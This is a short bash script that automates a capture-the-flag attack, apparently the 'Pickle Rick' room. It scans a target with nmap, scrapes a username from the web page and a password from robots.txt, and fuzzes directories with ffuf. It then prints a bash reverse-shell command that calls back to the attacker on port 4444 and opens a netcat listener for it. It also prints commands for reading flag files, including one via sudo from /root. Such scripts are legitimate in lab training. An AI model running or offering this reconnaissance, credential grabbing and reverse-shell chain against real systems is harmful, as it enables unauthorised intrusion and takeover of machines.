#!/bin/bash

echo "Rick and Morty"

read -p "Enter IP: " ip_addr

nmap $ip_addr -sV -T4 -o nmapScan

cat nmapScan | grep -oP '\d+(?=/tcp)' >> open_ports.txt
cat nmapScan | grep -oP '\d+(?=/tcp)' | grep -E '^(80|443|8080|8000|8443)$' >> http_ports.txt

curl http://$ip_addr/ | grep "Username:" | awk '{print $2}' >> username.txt
curl http://$ip_addr/robots.txt >> password.txt

ffuf -u http://$ip_addr/FUZZ -w /usr/share/wordlists/dirb/common.txt -e .php

echo ""
echo "Navigate to http://$ip_addr/login.php and insert with Username and Password"
cat username.txt
cat password.txt

echo "Type bash -c 'bash -i >& /dev/tcp/your IP/4444 0>&1' "
echo ""
echo " Type cat Sup3rS3cretPickl3Ingred.txt "
echo ""
echo " Type sudo cat /root/3rd.txt"

nc -lvnp 4444
